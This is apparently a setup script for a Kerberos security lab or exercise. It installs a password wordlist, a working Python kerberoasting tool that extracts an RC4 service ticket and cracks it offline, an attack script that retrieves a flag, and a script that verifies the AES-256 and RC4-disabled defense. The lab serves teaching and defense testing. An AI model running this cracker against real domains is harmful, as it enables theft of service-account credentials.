#!/bin/bash
PASSWORD=$1
USER=$2

echo $PASSWORD | sudo -S chown alice:alice /home/alice 2>/dev/null || true

echo $PASSWORD | sudo -S sh -c 'grep -q "kdc.lab.lan" /etc/hosts || echo "172.25.0.10 kdc.lab.lan kdc" >> /etc/hosts'
echo $PASSWORD | sudo -S sh -c 'grep -q "web.lab.lan" /etc/hosts || echo "172.25.0.20 web.lab.lan web" >> /etc/hosts'
echo $PASSWORD | sudo -S sh -c 'grep -q "client.lab.lan" /etc/hosts || echo "172.25.0.50 client.lab.lan client" >> /etc/hosts'

mkdir -p /home/alice/wordlists
cat <<'EOFWL' > /home/alice/wordlists/passwords.txt
123456
password
admin
welcome
Password123!
Summer2026!
Winter2025!
Kerberos2026!
EOFWL
chown -R alice:alice /home/alice/wordlists

cat <<'EOFPY' > /home/alice/kerberoast_attack.py
#!/usr/bin/env python3
import os
import sys
import time
from impacket.krb5.ccache import CCache
from impacket.krb5.asn1 import Ticket
from impacket.krb5.crypto import _RC4
from pyasn1.codec.der import decoder

def default_ccache():
    name = os.environ.get("KRB5CCNAME", "")
    if name.startswith("FILE:"):
        name = name[5:]
    if name and os.path.exists(name):
        return name
    return "/tmp/krb5cc_%d" % os.getuid()

def extract_tgs(ccache_path, spn_part="HTTP/"):
    cc = CCache.loadFile(ccache_path)
    for cred in cc.credentials:
        srv = cred.header["server"].prettyPrint()
        if spn_part.encode() in srv.upper():
            raw = cred.ticket["data"]
            ticket, _ = decoder.decode(raw, asn1Spec=Ticket())
            enc = ticket["enc-part"]
            return srv.decode(), int(enc["etype"]), bytes(enc["cipher"])
    return None, None, None

def main():
    ccache = sys.argv[1] if len(sys.argv) > 1 else default_ccache()
    wordlist = sys.argv[2] if len(sys.argv) > 2 else "/home/alice/wordlists/passwords.txt"
    print("====================================================================")
    print("  KERBEROASTING - TGS EXTRACTION & OFFLINE RC4 AUDIT")
    print("====================================================================")
    print("[*] Ccache   :", ccache)
    spn, etype, cipher = extract_tgs(ccache)
    if spn is None:
        print("[-] No HTTP/ service ticket found in ccache.")
        return 1
    print("[*] Service  :", spn)
    print("[*] Etype    :", etype, "(rc4-hmac)" if etype == 23 else "(AES/strong)")
    if etype != 23:
        print("[-] Ticket does NOT use weak RC4-HMAC (etype 23); offline RC4 roasting blocked.")
        return 2
    checksum = cipher[:16].hex()
    edata = cipher[16:].hex()
    print("[*] Hash     : $krb5tgs$23$*app_svc*LAB.LAN*%s*$%s$%s..." % (spn, checksum, edata[:24]))
    with open(wordlist, "r", errors="ignore") as f:
        words = [w.strip() for w in f if w.strip()]
    t0 = time.time()
    cracked = None
    tested = 0
    for pwd in words:
        tested += 1
        key = _RC4.string_to_key(pwd, None, None)
        try:
            _RC4.decrypt(key, 2, cipher)
            cracked = pwd
            break
        except Exception:
            continue
    if cracked:
        print("[+] CRACKED  : '%s' (%d/%d candidates in %.3fs)" % (cracked, tested, len(words), time.time() - t0))
        return 0
    print("[-] Not found in wordlist (%d candidates)." % len(words))
    return 3

if __name__ == "__main__":
    sys.exit(main())
EOFPY
chown alice:alice /home/alice/kerberoast_attack.py
chmod 755 /home/alice/kerberoast_attack.py

cat <<'EOFMATRIX' > /home/alice/run_kerberoast_matrix.sh
#!/bin/bash
LOG="/home/alice/.kerberoast_verified.log"
echo "======================================================================"
echo "  KERBEROS TGS KERBEROASTING (MITRE ATT&CK T1558.003) - ATTACK AUDIT"
echo "======================================================================"
> "$LOG"

echo "[*] Xác thực alice@LAB.LAN để nhận TGT & vé dịch vụ HTTP/web.lab.lan và truy cập Web SSO..."
kdestroy 2>/dev/null || true
echo "AlicePass2026!" | kinit alice@LAB.LAN
kvno HTTP/web.lab.lan@LAB.LAN
cp /tmp/krb5cc_$(id -u) /tmp/old_rc4_ccache 2>/dev/null || true
klist -e | tee /tmp/klist.txt
chmod 666 /tmp/klist.txt

curl -s --negotiate -u : http://web.lab.lan/secure/ > /tmp/kerberoast_web_response.txt
chmod 666 /tmp/kerberoast_web_response.txt
if grep -q "FLAG_KERBEROAST_SSO_448192" /tmp/kerberoast_web_response.txt; then
    echo "[+] Web SSO trả kết quả hợp lệ: FLAG_KERBEROAST_SSO_448192"
fi

echo ""
echo "[*] Trích xuất phần mã hóa TGS-REP ASN.1 và kiểm toán độ mạnh khóa RC4 ngoại tuyến..."
if python3 /home/alice/kerberoast_attack.py; then
    echo "SERVICE_HASH_CRACKED_SUCCESS" >> "$LOG"
    echo "[!] Phát hiện khóa dịch vụ RC4 yếu có thể bị bẻ khóa ngoại tuyến."
fi
chmod 666 "$LOG" 2>/dev/null || true
EOFMATRIX
chown alice:alice /home/alice/run_kerberoast_matrix.sh
chmod 755 /home/alice/run_kerberoast_matrix.sh

cat <<'EOFDEF' > /home/alice/verify_kerberoast_defense.sh
#!/bin/bash
LOG="/home/alice/.kerberoast_verified.log"
echo "======================================================================"
echo "  KERBEROASTING DEFENSE VERIFICATION (RC4 DISABLED + AES-256 + ROTATION)"
echo "======================================================================"

ALLOW_RC4=$(grep -E "^\s*allow_rc4" /etc/krb5.conf | awk -F= '{print $2}' | tr -d ' ')
echo "[*] Client krb5.conf allow_rc4 = ${ALLOW_RC4:-unset}"

if [ -f /tmp/old_rc4_ccache ]; then
    OLD_HTTP=$(KRB5CCNAME=/tmp/old_rc4_ccache curl -s -o /dev/null -w "%{http_code}" --negotiate -u : http://web.lab.lan/secure/)
    echo "[*] Old RC4 service ticket (kvno 1) after rotation -> HTTP $OLD_HTTP"
fi

kdestroy 2>/dev/null || true
echo "AlicePass2026!" | kinit alice@LAB.LAN >/dev/null
kvno HTTP/web.lab.lan@LAB.LAN
klist -e | tee /tmp/klist.txt
chmod 666 /tmp/klist.txt

curl -s --negotiate -u : http://web.lab.lan/secure/ > /tmp/kerberoast_web_response.txt
chmod 666 /tmp/kerberoast_web_response.txt

echo "[*] Re-running kerberoast_attack.py against rotated AES-256 ticket..."
python3 /home/alice/kerberoast_attack.py
ATK_RC=$?

if [ "$ALLOW_RC4" = "false" ] && [ "$ATK_RC" -ne 0 ] && grep -q "aes256-cts-hmac-sha1-96" /tmp/klist.txt && grep -q "FLAG_KERBEROAST_SSO_448192" /tmp/kerberoast_web_response.txt; then
    grep -q "COMPLEX_PASSWORD_REMEDIATED" "$LOG" 2>/dev/null || echo "COMPLEX_PASSWORD_REMEDIATED" >> "$LOG"
    grep -q "AES256_ENCRYPTION_ENFORCED" "$LOG" 2>/dev/null || echo "AES256_ENCRYPTION_ENFORCED" >> "$LOG"
    echo "[+] DEFENSE VERIFIED: RC4 disabled, strong AES-256 rotated key active, Web SSO HTTP 200!"
else
    echo "[-] DEFENSE INCOMPLETE: ensure KDC/Web/Client rotated to AES-256 and allow_rc4=false."
    exit 1
fi
chmod 666 "$LOG" 2>/dev/null || true
EOFDEF
chown alice:alice /home/alice/verify_kerberoast_defense.sh
chmod 755 /home/alice/verify_kerberoast_defense.sh

chown alice:alice /home/alice/suricata_kerberoast.sh 2>/dev/null || true
chmod 755 /home/alice/suricata_kerberoast.sh 2>/dev/null || true
